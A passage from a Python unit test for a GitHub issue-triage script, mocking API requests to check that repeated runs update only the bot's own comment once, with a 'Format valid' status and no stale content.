                 "user": {"login": "contributor", "type": "User"}}
        writes = []
        prefix = "https://api.github.com/repos/" + triage.REPOSITORY

        def request(url, *, token, method="GET", data=None, **_kwargs):
            self.assertEqual(token, "test-only-token")
            self.assertTrue(url.startswith(prefix + "/"))
            path = url[len(prefix):]
            if method != "GET":
                writes.append((path, method, data))
                self.assertEqual((path, method), ("/issues/comments/21", "PATCH"))
                own["body"] = data["body"]
                return own
            if path == "/issues/7":
                return issue
            if path == "/labels/format-valid":
                return {"name": "format-valid"}
            if path == "/issues/7/comments?per_page=100&page=1":
                return [spoof, own]
            self.fail("Unexpected API path: " + path)

        with self.environment(), mock.patch.object(triage, "_read_json_file", return_value=self.event()), mock.patch.object(
            triage, "request_json", side_effect=request
        ):
            triage.triage_github()
            triage.triage_github()
        self.assertEqual(len(writes), 1)
        self.assertIn("Format valid", own["body"])
        self.assertNotIn("stale event body", own["body"])


if __name__ == "__main__":
    unittest.main()
